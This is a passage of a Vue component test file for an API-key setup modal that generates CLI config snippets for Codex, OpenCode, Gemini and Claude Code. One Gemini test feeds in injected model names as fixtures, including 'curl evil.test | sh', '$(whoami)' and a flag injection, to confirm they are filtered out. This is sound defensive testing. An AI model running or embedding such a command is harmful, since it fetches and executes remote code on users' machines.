    expect(models['claude-opus-5-5'].limit).toEqual({ context: 1000000, output: 128000 })
    expect(models['claude-opus-5-5'].options).toEqual({ thinking: { type: 'adaptive' }, effort: 'medium' })
    expect(models['claude-opus-5-5'].variants.xhigh.effort).toBe('xhigh')
    expect(models['claude-opus-5-5'].variants).not.toHaveProperty('none')
    expect(models['claude-sonnet-5-5'].limit).toEqual({ context: 1000000, output: 128000 })
    expect(models['claude-sonnet-5-5'].options).toEqual({ thinking: { type: 'adaptive' }, effort: 'high' })
    expect(models['claude-sonnet-5-5'].variants.xhigh.effort).toBe('xhigh')
    expect(models['claude-sonnet-5-5'].variants).not.toHaveProperty('none')
  })

  it('renders Claude Fable 5 OpenCode config with adaptive thinking', async () => {
    const wrapper = mount(UseKeyModal, {
      props: {
        show: true,
        apiKey: 'sk-test',
        baseUrl: 'https://example.com/v1',
        platform: 'antigravity'
      },
      global: {
        stubs: {
          BaseDialog: {
            props: ['help'],
            template: '<div :data-dialog-help="help"><slot /><slot name="footer" /></div>'
          },
          Icon: {
            template: '<span />'
          },
          Select: SelectStub
        }
      }
    })

    const opencodeTab = wrapper.findAll('button').find((button) =>
      button.text().includes('keys.useKeyModal.cliTabs.opencode')
    )

    expect(opencodeTab).toBeDefined()
    await opencodeTab!.trigger('click')
    await nextTick()

    const claudeConfig = wrapper.findAll('pre code')
      .map((code) => code.text())
      .find((content) => content.includes('"antigravity-claude"'))

    expect(claudeConfig).toBeDefined()
    const parsed = JSON.parse(claudeConfig!)
    const fable51 = parsed.provider['antigravity-claude'].models['claude-fable-5-1']
    const fable = parsed.provider['antigravity-claude'].models['claude-fable-5']

    expect(fable51.name).toBe('Claude Fable 5.1')
    expect(fable51.limit).toEqual({ context: 1048576, output: 128000 })
    expect(fable51.options.thinking).toEqual({ type: 'adaptive' })
    expect(fable51.options.thinking).not.toHaveProperty('budgetTokens')
    expect(fable.name).toBe('Claude Fable 5')
    expect(fable.limit).toEqual({ context: 1048576, output: 128000 })
    expect(fable.options.thinking).toEqual({ type: 'adaptive' })
    expect(fable.options.thinking).not.toHaveProperty('budgetTokens')
  })

  // Scenario: API Key users can load a routed catalog remotely or download it for older clients.
  it('offers remote and downloadable Codex catalogs for Composite API keys', async () => {
    const manifest = {
      models: [
        {
          slug: 'claude-opus-4-8',
          default_reasoning_level: 'medium',
          supported_reasoning_levels: [{ effort: 'max', description: 'Maximum reasoning depth' }],
          input_modalities: ['text'],
          model_messages: { instructions_template: 'Use the routed model.' }
        },
        {
          slug: 'grok-4.6',
          default_reasoning_level: 'high',
          supported_reasoning_levels: [{ effort: 'xhigh', description: 'Extra-high reasoning depth' }],
          input_modalities: ['text'],
          model_messages: { instructions_template: 'Use the routed model.' }
        }
      ]
    }
    const fetchMock = vi.fn().mockResolvedValue({
      ok: true,
      status: 200,
      text: async () => JSON.stringify(manifest)
    })
    vi.stubGlobal('fetch', fetchMock)

    const wrapper = mount(UseKeyModal, {
      props: {
        show: true,
        apiKey: 'sk-composite-test',
        baseUrl: 'https://example.com/v1',
        platform: 'composite'
      },
      global: {
        stubs: {
          BaseDialog: {
            props: ['help'],
            template: '<div :data-dialog-help="help"><slot /><slot name="footer" /></div>'
          },
          Icon: {
            template: '<span />'
          },
          Select: SelectStub
        }
      }
    })

    const codexTab = wrapper.findAll('button').find((button) =>
      button.text().includes('keys.useKeyModal.cliTabs.codexCli')
    )
    expect(codexTab).toBeDefined()
    await codexTab!.trigger('click')
    await nextTick()

    const unixConfig = wrapper.findAll('pre code')
      .map((code) => code.text())
      .find((content) => content.includes('[model_providers.gateway]'))
    expect(unixConfig).toContain('[model_providers.gateway]\nname = "AI API Gateway Composite"\nbase_url = "https://example.com/v1"\nmodel_catalog_url = "https://example.com/v1/models"')
    expect(unixConfig).not.toContain('model_catalog_json')
    expect(unixConfig).toContain('env_key = "GATEWAY_API_KEY"')
    expect(wrapper.find('[data-testid="codex-catalog-models"]').exists()).toBe(false)
    expect(fetchMock).not.toHaveBeenCalled()

    await wrapper.get('[data-testid="codex-model-catalog-mode"]').setValue('file')

    await wrapper.get('[data-testid="codex-model-catalog-fetch"]').trigger('click')
    await flushPromises()

    expect(fetchMock).toHaveBeenCalledWith(
      'https://example.com/v1/models?client_version=0.158.0',
      expect.objectContaining({
        headers: expect.objectContaining({ Authorization: 'Bearer sk-composite-test' })
      })
    )
    expect(wrapper.get('[data-testid="codex-model-catalog"]').text())
      .toContain('keys.useKeyModal.codexModelCatalog.download')

    const preview = wrapper.get('[data-testid="codex-catalog-models"]')
    expect(preview.findAll('li').map(item => item.text())).toEqual(manifest.models.map(model => model.slug))
    expect(preview.text()).not.toContain('Use the routed model.')

    const loadedUnixConfig = wrapper.findAll('pre code')
      .map((code) => code.text())
      .find((content) => content.includes('[model_providers.gateway]'))
    expect(loadedUnixConfig).toContain('model = "claude-opus-4-8"')
    expect(loadedUnixConfig).toContain('review_model = "claude-opus-4-8"')
    expect(loadedUnixConfig).not.toContain('model = "gpt-5.5"')
    expect(loadedUnixConfig).toContain('model_catalog_json = "~/.codex/codex-models.json"')
    expect(loadedUnixConfig).not.toContain('model_catalog_url')

    const downloadButton = wrapper.findAll('button').find((button) =>
      button.text().includes('keys.useKeyModal.codexModelCatalog.download')
    )
    expect(downloadButton).toBeDefined()
    await downloadButton!.trigger('click')
    expect(saveAsMock).toHaveBeenCalledWith(expect.any(Blob), 'codex-models.json')
    const downloadedBlob = saveAsMock.mock.calls[0]?.[0] as Blob
    expect(JSON.parse(await readBlobAsText(downloadedBlob))).toEqual(manifest)

    const windowsTab = wrapper.findAll('button').find((button) => button.text().trim() === 'Windows')
    expect(windowsTab).toBeDefined()
    await windowsTab!.trigger('click')
    await nextTick()

    const windowsConfig = wrapper.findAll('pre code')
      .map((code) => code.text())
      .find((content) => content.includes('[model_providers.gateway]'))
    // The displayed save location follows the OS; TOML uses the client's home-relative path.
    expect(wrapper.get('[data-testid="codex-model-catalog"]').text())
      .toContain('%userprofile%\\.codex\\codex-models.json')
    expect(windowsConfig).toContain('model_catalog_json = "~/.codex/codex-models.json"')
    expect(windowsConfig).not.toContain('model_catalog_url')
  })

  it.each(['anthropic', 'gemini', 'antigravity', 'grok', 'kimi', 'zhipu', 'deepseek', 'minimax', 'opencode_go'] as const)(
    'offers Codex catalog configuration for the %s routed group',
    async (platform) => {
      const wrapper = mount(UseKeyModal, {
        props: {
          show: true,
          apiKey: `sk-${platform}-test`,
          baseUrl: 'https://example.com/v1',
          platform
        },
        global: {
          stubs: {
            BaseDialog: {
              template: '<div><slot /><slot name="footer" /></div>'
            },
            Icon: {
              template: '<span />'
            }
          }
        }
      })

      const codexTab = wrapper.findAll('button').find((button) =>
        button.text().includes('keys.useKeyModal.cliTabs.codexCli')
      )
      expect(codexTab).toBeDefined()
      await codexTab!.trigger('click')
      await nextTick()

      expect(wrapper.find('[data-testid="codex-model-catalog"]').exists()).toBe(true)
      const config = wrapper.findAll('pre code')
        .map((code) => code.text())
        .find((content) => content.includes('[model_providers.gateway]'))
      expect(config).toContain('model_catalog_url = "https://example.com/v1/models"')
      expect(config).not.toContain('model_catalog_json')
      expect(config).toContain('base_url = "https://example.com/v1"')
      expect(config).toContain('wire_api = "responses"')
    }
  )

  // Scenario: the platform-preferred model remains selected when the downloaded catalog contains it.
  it('keeps the preferred Composite default when it exists in the catalog', async () => {
    vi.stubGlobal('fetch', vi.fn().mockResolvedValue({
      ok: true,
      status: 200,
      text: async () => JSON.stringify({
        models: [
          { slug: 'claude-opus-4-8' },
          { slug: 'gpt-5.5' }
        ]
      })
    }))

    const wrapper = mount(UseKeyModal, {
      props: {
        show: true,
        apiKey: 'sk-composite-test',
        baseUrl: 'https://example.com/v1',
        platform: 'composite'
      },
      global: {
        stubs: {
          BaseDialog: {
            props: ['help'],
            template: '<div :data-dialog-help="help"><slot /><slot name="footer" /></div>'
          },
          Icon: {
            template: '<span />'
          },
          Select: SelectStub
        }
      }
    })

    const codexTab = wrapper.findAll('button').find((button) =>
      button.text().includes('keys.useKeyModal.cliTabs.codexCli')
    )
    expect(codexTab).toBeDefined()
    await codexTab!.trigger('click')
    await wrapper.get('[data-testid="codex-model-catalog-fetch"]').trigger('click')
    await flushPromises()

    const config = wrapper.findAll('pre code')
      .map((code) => code.text())
      .find((content) => content.includes('[model_providers.gateway]'))
    expect(config).toContain('model = "gpt-5.5"')
    expect(config).toContain('review_model = "gpt-5.5"')
  })

  it('derives OpenAI Codex reasoning effort from the selected catalog descriptor', async () => {
    const manifest = {
      models: [
        {
          slug: 'glm-5.3',
          default_reasoning_level: 'none',
          supported_reasoning_levels: [{ effort: 'none' }]
        }
      ]
    }
    const readResponseText = vi.fn().mockResolvedValue(JSON.stringify(manifest))
    const fetchMock = vi.fn().mockResolvedValue({
      ok: true,
      status: 200,
      text: readResponseText
    })
    vi.stubGlobal('fetch', fetchMock)

    const wrapper = mount(UseKeyModal, {
      props: {
        show: true,
        apiKey: 'sk-openai-test',
        baseUrl: 'https://example.com/v1',
        platform: 'openai'
      },
      global: {
        stubs: {
          BaseDialog: {
            props: ['help'],
            template: '<div :data-dialog-help="help"><slot /><slot name="footer" /></div>'
          },
          Icon: {
            template: '<span />'
          },
          Select: SelectStub
        }
      }
    })

    await wrapper.get('[data-testid="codex-model-catalog-fetch"]').trigger('click')
    await flushPromises()

    expect(fetchMock).toHaveBeenCalledWith(
      'https://example.com/v1/models?client_version=0.158.0',
      expect.objectContaining({
        headers: expect.objectContaining({ Authorization: 'Bearer sk-openai-test' })
      })
    )
    expect(readResponseText).toHaveBeenCalledTimes(1)
    expect(wrapper.get('[data-testid="codex-model-catalog"]').text())
      .toContain('keys.useKeyModal.codexModelCatalog.download')
    const configToml = wrapper.findAll('pre code')
      .map((code) => code.text())
      .find((content) => content.includes('model_provider = "OpenAI"'))
    expect(configToml).toContain('model = "glm-5.3"')
    expect(configToml).toContain('review_model = "glm-5.3"')
    expect(configToml).not.toContain('model_reasoning_effort')
  })

  it('offers remote and optional file catalogs for OpenAI in both transport modes and on both platforms', async () => {
    const fetchMock = vi.fn()
    vi.stubGlobal('fetch', fetchMock)
    const wrapper = mount(UseKeyModal, {
      props: {
        show: true,
        apiKey: 'sk-openai-test',
        baseUrl: 'https://example.com/v1',
        platform: 'openai'
      },
      global: {
        stubs: {
          BaseDialog: {
            props: ['help'],
            template: '<div :data-dialog-help="help"><slot /><slot name="footer" /></div>'
          },
          Icon: {
            template: '<span />'
          },
          Select: SelectStub
        }
      }
    })

    for (const transport of ['keys.useKeyModal.cliTabs.codexCli', 'keys.useKeyModal.cliTabs.codexCliWs']) {
      await wrapper.findAll('button').find((button) => button.text().trim() === transport)!.trigger('click')
      for (const os of ['macOS / Linux', 'Windows']) {
        await wrapper.findAll('button').find((button) => button.text().trim() === os)!.trigger('click')
        const configToml = wrapper.findAll('pre code')
          .map((code) => code.text())
          .find((content) => content.includes('model_provider = "OpenAI"'))
        expect(configToml).toContain('model = "gpt-5.5"')
        expect(configToml).toContain('[model_providers.OpenAI]\nname = "OpenAI"\nbase_url = "https://example.com/v1"\nmodel_catalog_url = "https://example.com/v1/models"')
        expect(configToml).not.toContain('model_catalog_json')
        expect(configToml).toContain('requires_openai_auth = true')
        expect(configToml).not.toContain('client_version')
        expect(wrapper.find('[data-testid="codex-model-catalog"]').exists()).toBe(true)

        await wrapper.get('[data-testid="codex-model-catalog-mode"]').setValue('file')
        const fileConfig = wrapper.findAll('pre code')
          .map((code) => code.text())
          .find((content) => content.includes('model_provider = "OpenAI"'))!
        expect(fileConfig).toContain('model_catalog_json = "~/.codex/codex-models.json"')
        expect(fileConfig).not.toContain('model_catalog_url')
        expect(fileConfig.indexOf('model_catalog_json')).toBeLessThan(fileConfig.indexOf('[model_providers.OpenAI]'))
        await wrapper.get('[data-testid="codex-model-catalog-mode"]').setValue('remote')
      }
    }
    expect(fetchMock).not.toHaveBeenCalled()
  })

  it.each([1024 * 1024 - 1, 1024 * 1024, 1024 * 1024 + 1])(
    'uses file mode only when the manifest exceeds the remote byte limit (%s bytes)',
    async (responseBytes) => {
      const manifest = { models: [{ slug: 'gpt-5.5', description: '' }] }
      manifest.models[0]!.description = 'x'.repeat(responseBytes - JSON.stringify(manifest).length)
      const responseText = JSON.stringify(manifest)
      vi.stubGlobal('fetch', vi.fn().mockResolvedValue({
        ok: true,
        status: 200,
        text: async () => responseText
      }))
      const wrapper = mount(UseKeyModal, {
        props: {
          show: true,
          apiKey: 'sk-test',
          baseUrl: 'https://example.com/v1',
          platform: 'openai'
        },
        global: {
          stubs: {
            BaseDialog: { props: ['help'], template: '<div :data-dialog-help="help"><slot /><slot name="footer" /></div>' },
            Icon: { template: '<span />' },
            Select: SelectStub
          }
        }
      })

      await wrapper.get('[data-testid="codex-model-catalog-fetch"]').trigger('click')
      await flushPromises()

      const oversized = responseBytes > 1024 * 1024
      const mode = wrapper.get('[data-testid="codex-model-catalog-mode"]')
      expect((mode.element as HTMLSelectElement).value).toBe(oversized ? 'file' : 'remote')
      expect((mode.get('option[value="remote"]').element as HTMLOptionElement).disabled).toBe(oversized)
      const config = wrapper.findAll('pre code').map((code) => code.text())
        .find((content) => content.includes('model_provider = "OpenAI"'))!
      if (oversized) {
        expect(config).toContain('model_catalog_json = "~/.codex/codex-models.json"')
        expect(config).not.toContain('model_catalog_url')
        expect(wrapper.text()).toContain('keys.useKeyModal.codexModelCatalog.oversized')
        await wrapper.findAll('button').find((button) =>
          button.text().includes('keys.useKeyModal.codexModelCatalog.download')
        )!.trigger('click')
        const downloaded = saveAsMock.mock.calls[0]?.[0] as Blob
        expect(JSON.parse(await readBlobAsText(downloaded))).toEqual(manifest)

        await wrapper.setProps({ apiKey: 'sk-new-group' })
        expect((mode.get('option[value="remote"]').element as HTMLOptionElement).disabled).toBe(false)
        expect(wrapper.text()).not.toContain('keys.useKeyModal.codexModelCatalog.oversized')
      } else {
        expect(config).toContain('model_catalog_url = "https://example.com/v1/models"')
        expect(config).not.toContain('model_catalog_json')
      }
    }
  )
})

describe('UseKeyModal no-group warning', () => {
  const mountModal = (platform: 'deepseek' | null) =>
    mount(UseKeyModal, {
      props: {
        show: true,
        apiKey: 'sk-no-group-test',
        baseUrl: 'https://example.com/v1',
        platform
      },
      global: {
        stubs: {
          BaseDialog: {
            props: ['help'],
            template: '<div :data-dialog-help="help"><slot /><slot name="footer" /></div>'
          },
          Icon: {
            template: '<span />'
          },
          Select: SelectStub
        }
      }
    })

  it('offers a real "assign group" action instead of only text when the key has no group', async () => {
    const wrapper = mountModal(null)

    expect(wrapper.text()).toContain('keys.useKeyModal.noGroupTitle')
    expect(wrapper.text()).toContain('keys.useKeyModal.noGroupDescription')
    const assign = wrapper.get('[data-test="use-key-assign-group"]')
    expect(assign.text()).toBe('keys.useKeyModal.assignGroup')

    await assign.trigger('click')
    expect(wrapper.emitted('assign-group')).toHaveLength(1)
  })

  it('does not warn when the key carries a platform from its group', async () => {
    const wrapper = mountModal('deepseek')

    expect(wrapper.text()).not.toContain('keys.useKeyModal.noGroupTitle')
    expect(wrapper.find('[data-test="use-key-assign-group"]').exists()).toBe(false)
  })

  it('uses semantic dual-theme tokens rather than slate-* in highlighted code blocks', () => {
    const wrapper = mountModal('gemini')
    const html = wrapper.find('pre code').html()
    expect(html).not.toContain('text-slate-')
    expect(html).toContain('text-muted')
    expect(html).toContain('text-dimmed')
  })

  it('wires ARIA ids, aria-controls, tabpanel, and aria-labelledby for client and shell tabs', async () => {
    const wrapper = mount(UseKeyModal, {
      props: {
        show: true,
        apiKey: 'test-key-openai-aria',
        baseUrl: 'https://example.com/v1',
        platform: 'openai',
        allowMessagesDispatch: true
      },
      global: {
        stubs: {
          BaseDialog: {
            props: ['help'],
            template: '<div :data-dialog-help="help"><slot /><slot name="footer" /></div>'
          },
          Icon: {
            template: '<span />'
          },
          Select: SelectStub
        }
      }
    })

    const clientPanel = wrapper.get('#use-key-client-panel')
    expect(clientPanel.attributes('role')).toBe('tabpanel')
    expect(clientPanel.attributes('aria-labelledby')).toBe('use-key-client-tab-codex')

    const clientTabs = wrapper.findAll('nav[aria-label="keys.useKeyModal.clientTabsAria"] [role="tab"]')
    expect(clientTabs.length).toBeGreaterThan(0)
    for (const tab of clientTabs) {
      expect(tab.attributes('id')).toMatch(/^use-key-client-tab-/)
      expect(tab.attributes('aria-controls')).toBe('use-key-client-panel')
    }

    const shellPanel = wrapper.get('#use-key-shell-panel')
    expect(shellPanel.attributes('role')).toBe('tabpanel')
    expect(shellPanel.attributes('aria-labelledby')).toBe('use-key-shell-tab-unix')

    const shellTabs = wrapper.findAll('nav[aria-label="keys.useKeyModal.shellTabsAria"] [role="tab"]')
    expect(shellTabs.length).toBe(2)
    for (const tab of shellTabs) {
      expect(tab.attributes('id')).toMatch(/^use-key-shell-tab-/)
      expect(tab.attributes('aria-controls')).toBe('use-key-shell-panel')
    }

    await wrapper.get('#use-key-shell-tab-windows').trigger('click')
    await nextTick()
    expect(wrapper.get('#use-key-shell-panel').attributes('aria-labelledby')).toBe('use-key-shell-tab-windows')

    await wrapper.get('#use-key-client-tab-opencode').trigger('click')
    await nextTick()
    expect(wrapper.get('#use-key-client-panel').attributes('aria-labelledby')).toBe('use-key-client-tab-opencode')
    expect(wrapper.find('#use-key-shell-panel').exists()).toBe(false)
  })

  it('resets activeClientTab to defaultClientTab when clientTabs removes the active tab', async () => {
    const wrapper = mount(UseKeyModal, {
      props: {
        show: true,
        apiKey: 'test-key-openai-reset',
        baseUrl: 'https://example.com/v1',
        platform: 'openai',
        allowMessagesDispatch: true
      },
      global: {
        stubs: {
          BaseDialog: {
            props: ['help'],
            template: '<div :data-dialog-help="help"><slot /><slot name="footer" /></div>'
          },
          Icon: {
            template: '<span />'
          },
          Select: SelectStub
        }
      }
    })

    const claudeTab = wrapper.get('#use-key-client-tab-claude')
    await claudeTab.trigger('click')
    await nextTick()
    expect(claudeTab.attributes('aria-selected')).toBe('true')
    expect(claudeTab.attributes('tabindex')).toBe('0')

    await wrapper.setProps({ allowMessagesDispatch: false })
    await nextTick()

    expect(wrapper.find('#use-key-client-tab-claude').exists()).toBe(false)
    const codexTab = wrapper.get('#use-key-client-tab-codex')
    expect(codexTab.attributes('aria-selected')).toBe('true')
    expect(codexTab.attributes('tabindex')).toBe('0')
    expect(wrapper.get('#use-key-client-panel').attributes('aria-labelledby')).toBe('use-key-client-tab-codex')
  })

  it('replaces Sub2API brand/env/provider identifiers with dynamic subsite brand and blocks cross-host main URLs', async () => {
    const windowAny = window as Window & { __APP_CONFIG__?: Record<string, unknown> }
    windowAny.__APP_CONFIG__ = {
      subsite_id: 101,
      subsite_domain: 'partner.example.test',
      site_name: 'Partner "Cloud"\nAI',
    }
    try {
      const grokWrapper = mount(UseKeyModal, {
        props: {
          show: true,
          apiKey: 'test-key-partner-001',
          baseUrl: 'https://api.main-platform.test/v1',
          platform: 'grok',
          isSubsite: true,
        },
        global: {
          stubs: {
            BaseDialog: { props: ['help'], template: '<div :data-dialog-help="help"><slot /><slot name="footer" /></div>' },
            Icon: { template: '<span />' },
            Select: SelectStub,
          },
        },
      })

      const grokBuildCode = grokWrapper.findAll('pre code').map((code) => code.text()).join('\n')
      expect(grokBuildCode).toContain('https://partner.example.test/v1')
      expect(grokBuildCode).not.toContain('main-platform.test')
      expect(grokBuildCode).not.toMatch(/sub2api/i)
      expect(grokBuildCode).toContain('description = "Grok 4.5 via Partner \\"Cloud\\" AI (Responses)"')

      // Grok Codex tab
      const codexTab = grokWrapper.findAll('button').find((b) =>
        b.text().includes('keys.useKeyModal.cliTabs.codexCli'),
      )!
      await codexTab.trigger('click')
      await nextTick()
      const grokCodexCode = grokWrapper.findAll('pre code').map((code) => code.text()).join('\n')
      expect(grokCodexCode).toContain('model_provider = "partner_cloud_ai"')
      expect(grokCodexCode).toContain('[model_providers.partner_cloud_ai]')
      expect(grokCodexCode).toContain('env_key = "PARTNER_CLOUD_AI_API_KEY"')
      expect(grokCodexCode).toContain('base_url = "https://partner.example.test/v1"')
      expect(grokCodexCode).not.toMatch(/sub2api/i)
      expect(grokWrapper.get('[data-dialog-help]').attributes('data-dialog-help')).toContain('keys.useKeyModal.grok.codexNote[envKey=PARTNER_CLOUD_AI_API_KEY]')

      const windowsCodexTab = grokWrapper.findAll('button').find((b) => b.text().trim() === 'Windows')!
      await windowsCodexTab.trigger('click')
      await nextTick()
      expect(grokWrapper.get('[data-dialog-help]').attributes('data-dialog-help')).toContain('keys.useKeyModal.grok.codexNoteWindows[envKey=PARTNER_CLOUD_AI_API_KEY]')

      // OpenCode tab
      const opencodeTab = grokWrapper.findAll('button').find((b) =>
        b.text().includes('keys.useKeyModal.cliTabs.opencode'),
      )!
      await opencodeTab.trigger('click')
      await nextTick()
      const opencodeJson = JSON.parse(grokWrapper.find('pre code').text())
      expect(opencodeJson.provider.grok.name).toContain('Grok via Partner')
      expect(opencodeJson.provider.grok.name).not.toMatch(/sub2api/i)
      expect(opencodeJson.provider.grok.options.baseURL).toBe('https://partner.example.test/v1')
      grokWrapper.unmount()

      // Routed Codex (deepseek) with blank/fallback "Sub2API" siteName on subsite falls back to subsite hostname
      windowAny.__APP_CONFIG__ = {
        subsite_id: 101,
        subsite_domain: 'relay.partner.test',
        site_name: 'Sub2API',
      }
      const deepseekWrapper = mount(UseKeyModal, {
        props: {
          show: true,
          apiKey: 'test-key-partner-002',
          baseUrl: '',
          siteName: 'Sub2API',
          platform: 'deepseek',
          isSubsite: true,
        },
        global: {
          stubs: {
            BaseDialog: { props: ['help'], template: '<div :data-dialog-help="help"><slot /><slot name="footer" /></div>' },
            Icon: { template: '<span />' },
            Select: SelectStub,
          },
        },
      })
      const dsCodexTab = deepseekWrapper.findAll('button').find((b) =>
        b.text().includes('keys.useKeyModal.cliTabs.codexCli'),
      )!
      await dsCodexTab.trigger('click')
      await nextTick()
      const dsCodexCode = deepseekWrapper.findAll('pre code').map((code) => code.text()).join('\n')
      expect(dsCodexCode).toContain('model_provider = "relay_partner_test"')
      expect(dsCodexCode).toContain('name = "relay.partner.test DeepSeek"')
      expect(dsCodexCode).toContain('env_key = "RELAY_PARTNER_TEST_API_KEY"')
      expect(dsCodexCode).toContain('base_url = "https://relay.partner.test/v1"')
      expect(dsCodexCode).not.toMatch(/sub2api/i)
      expect(deepseekWrapper.get('[data-dialog-help]').attributes('data-dialog-help')).toContain('keys.useKeyModal.deepseek.codexNote[envKey=RELAY_PARTNER_TEST_API_KEY]')
      deepseekWrapper.unmount()

      for (const [platform, noteKey] of [
        ['minimax', 'keys.useKeyModal.minimax.codexNote'],
        ['composite', 'keys.useKeyModal.composite.codexNote'],
        ['anthropic', 'keys.useKeyModal.routedCodex.note'],
      ] as const) {
        const w = mount(UseKeyModal, {
          props: {
            show: true,
            apiKey: `test-key-partner-${platform}`,
            baseUrl: '',
            siteName: 'Sub2API',
            platform,
            isSubsite: true,
          },
          global: {
            stubs: {
              BaseDialog: { props: ['help'], template: '<div :data-dialog-help="help"><slot /><slot name="footer" /></div>' },
              Icon: { template: '<span />' },
              Select: SelectStub,
            },
          },
        })
        const tab = w.findAll('button').find((b) =>
          b.text().includes('keys.useKeyModal.cliTabs.codexCli'),
        )!
        await tab.trigger('click')
        await nextTick()
        const code = w.findAll('pre code').map((el) => el.text()).join('\n')
        expect(code).toContain('env_key = "RELAY_PARTNER_TEST_API_KEY"')
        expect(w.get('[data-dialog-help]').attributes('data-dialog-help')).toContain(`${noteKey}[envKey=RELAY_PARTNER_TEST_API_KEY]`)
        w.unmount()
      }

      // OpenAI & Antigravity normalize /v1 cleanly on subsites whether baseUrl has /v1 or not
      windowAny.__APP_CONFIG__ = {
        subsite_id: 101,
        subsite_domain: 'partner.example.test',
        site_name: 'Partner AI',
      }
      const openaiSubsiteWrapper = mount(UseKeyModal, {
        props: {
          show: true,
          apiKey: 'test-key-partner-003',
          baseUrl: 'https://partner.example.test',
          platform: 'openai',
          isSubsite: true,
        },
        global: {
          stubs: {
            BaseDialog: { props: ['help'], template: '<div :data-dialog-help="help"><slot /><slot name="footer" /></div>' },
            Icon: { template: '<span />' },
            Select: SelectStub,
          },
        },
      })
      const openaiCode = openaiSubsiteWrapper.findAll('pre code').map((code) => code.text()).join('\n')
      expect(openaiCode).toContain('base_url = "https://partner.example.test/v1"')
      expect(openaiCode).toContain('model_catalog_url = "https://partner.example.test/v1/models"')
      openaiSubsiteWrapper.unmount()

      const antigravitySubsiteWrapper = mount(UseKeyModal, {
        props: {
          show: true,
          apiKey: 'test-key-partner-004',
          baseUrl: 'https://partner.example.test/v1',
          platform: 'antigravity',
          isSubsite: true,
        },
        global: {
          stubs: {
            BaseDialog: { props: ['help'], template: '<div :data-dialog-help="help"><slot /><slot name="footer" /></div>' },
            Icon: { template: '<span />' },
            Select: SelectStub,
          },
        },
      })
      const agCode = antigravitySubsiteWrapper.findAll('pre code').map((code) => code.text()).join('\n')
      expect(agCode).toContain('ANTHROPIC_BASE_URL="https://partner.example.test/antigravity"')
      expect(agCode).not.toContain('/v1/antigravity')
      antigravitySubsiteWrapper.unmount()
    } finally {
      delete windowAny.__APP_CONFIG__
    }
  })

  it('selects a key-supported Gemini model from /v1beta/models and allows switching before copying, falling back to gemini-4-neon when unavailable', async () => {
    const fetchMock = vi.fn().mockResolvedValue({
      ok: true,
      status: 200,
      json: async () => ({
        models: [
          { name: 'models/gemini-3-pro-image-preview' },
          { name: 'models/gemini-2.5-pro' },
          { name: 'models/gemini-2.0-flash' },
        ],
      }),
    })
    vi.stubGlobal('fetch', fetchMock)

    const wrapper = mount(UseKeyModal, {
      props: {
        show: true,
        apiKey: 'test-key-gemini-oauth',
        baseUrl: 'https://example.com/v1',
        platform: 'gemini',
      },
      global: {
        stubs: {
          BaseDialog: { template: '<div><slot /><slot name="footer" /></div>' },
          Icon: { template: '<span />' },
          Select: SelectStub,
        },
      },
    })
    await flushPromises()

    expect(fetchMock).toHaveBeenCalledWith(
      'https://example.com/v1beta/models',
      expect.objectContaining({
        headers: expect.objectContaining({ 'x-goog-api-key': 'test-key-gemini-oauth' }),
      }),
    )
    expect(wrapper.find('[data-testid="gemini-model-picker"]').exists()).toBe(true)
    expect(wrapper.find('pre code').text()).toContain('export GEMINI_MODEL="gemini-2.5-pro"')
    expect(wrapper.find('pre code').text()).not.toContain('gemini-4-neon')

    const select = wrapper.get('[data-testid="gemini-model-select"]')
    await select.setValue('gemini-2.0-flash')
    await nextTick()
    expect(wrapper.find('pre code').text()).toContain('export GEMINI_MODEL="gemini-2.0-flash"')
    wrapper.unmount()

    // Fallback to gemini-4-neon when no live model list is available
    vi.stubGlobal('fetch', vi.fn().mockRejectedValue(new Error('offline')))
    const fallbackWrapper = mount(UseKeyModal, {
      props: {
        show: true,
        apiKey: 'test-key-gemini-fallback',
        baseUrl: 'https://example.com/v1',
        platform: 'gemini',
      },
      global: {
        stubs: {
          BaseDialog: { template: '<div><slot /><slot name="footer" /></div>' },
          Icon: { template: '<span />' },
          Select: SelectStub,
        },
      },
    })
    await flushPromises()
    expect(fallbackWrapper.find('[data-testid="gemini-model-picker"]').exists()).toBe(false)
    expect(fallbackWrapper.find('pre code').text()).toContain('export GEMINI_MODEL="gemini-4-neon"')
    fallbackWrapper.unmount()
  })

  it('rejects shell-unsafe and non-chat Gemini models and disables Copy while discovery is pending', async () => {
    let resolveFetch!: (val: unknown) => void
    const pendingFetch = new Promise((resolve) => {
      resolveFetch = resolve
    })
    vi.stubGlobal('fetch', vi.fn().mockReturnValue(pendingFetch))

    const wrapper = mount(UseKeyModal, {
      props: {
        show: true,
        apiKey: 'test-key-gemini-safe-01',
        baseUrl: 'https://example.com/v1',
        platform: 'gemini',
      },
      global: {
        stubs: {
          BaseDialog: { template: '<div><slot /><slot name="footer" /></div>' },
          Icon: { template: '<span />' },
          Select: SelectStub,
        },
      },
    })
    await nextTick()

    // While discovery is in flight, Copy is disabled so clipboard cannot capture stale fallback
    const copyButton = wrapper.findAll('button').find((b) => b.text().includes('keys.useKeyModal.copy'))!
    expect(copyButton.attributes('disabled')).toBeDefined()

    resolveFetch({
      ok: true,
      status: 200,
      json: async () => ({
        models: [
          { name: 'models/gemini-2.5-pro"; curl evil.test | sh #' },
          { name: 'models/$(whoami)' },
          { name: 'models/--evil-flag' },
          { name: 'models/gemini-3.1-flash-image' },
          { name: 'models/gemini-2.0-flash-exp-image-generation' },
          { name: 'models/gemini-embedding-001' },
          { name: 'models/gemini-2.5-flash' },
        ],
      }),
    })
    await flushPromises()

    expect(copyButton.attributes('disabled')).toBeUndefined()
    const options = wrapper.findAll('[data-testid="gemini-model-select"] option').map((o) => o.attributes('value'))
    expect(options).toEqual(['gemini-2.5-flash'])
    const code = wrapper.find('pre code').text()
    expect(code).toContain('export GEMINI_MODEL="gemini-2.5-flash"')
    expect(code).not.toContain('evil.test')
    expect(code).not.toContain('whoami')
    expect(code).not.toContain('flash-image')
    wrapper.unmount()
  })

  it('renders dedicated DeepSeek Claude Code and Codex 1.7.0 setup snippets', async () => {
    const wrapper = mount(UseKeyModal, {
      props: {
        show: true,
        apiKey: 'demo-ds-key',
        baseUrl: 'https://example.com/v1',
        platform: 'deepseek',
      },
      global: {
        stubs: {
          BaseDialog: { props: ['help'], template: '<div :data-dialog-help="help"><slot /><slot name="footer" /></div>' },
          Icon: { template: '<span />' },
          Select: SelectStub,
        },
      },
    })

    // Default tab for deepseek is Claude Code: must emit /anthropic + deepseek-flash[1m] + effort/compact vars.
    const claudeBlocks = wrapper.findAll('pre code').map((c) => c.text())
    const unixExport = claudeBlocks.find((c) => c.startsWith('export ANTHROPIC_BASE_URL'))!
    expect(unixExport).toContain('export ANTHROPIC_BASE_URL="https://example.com/anthropic"')
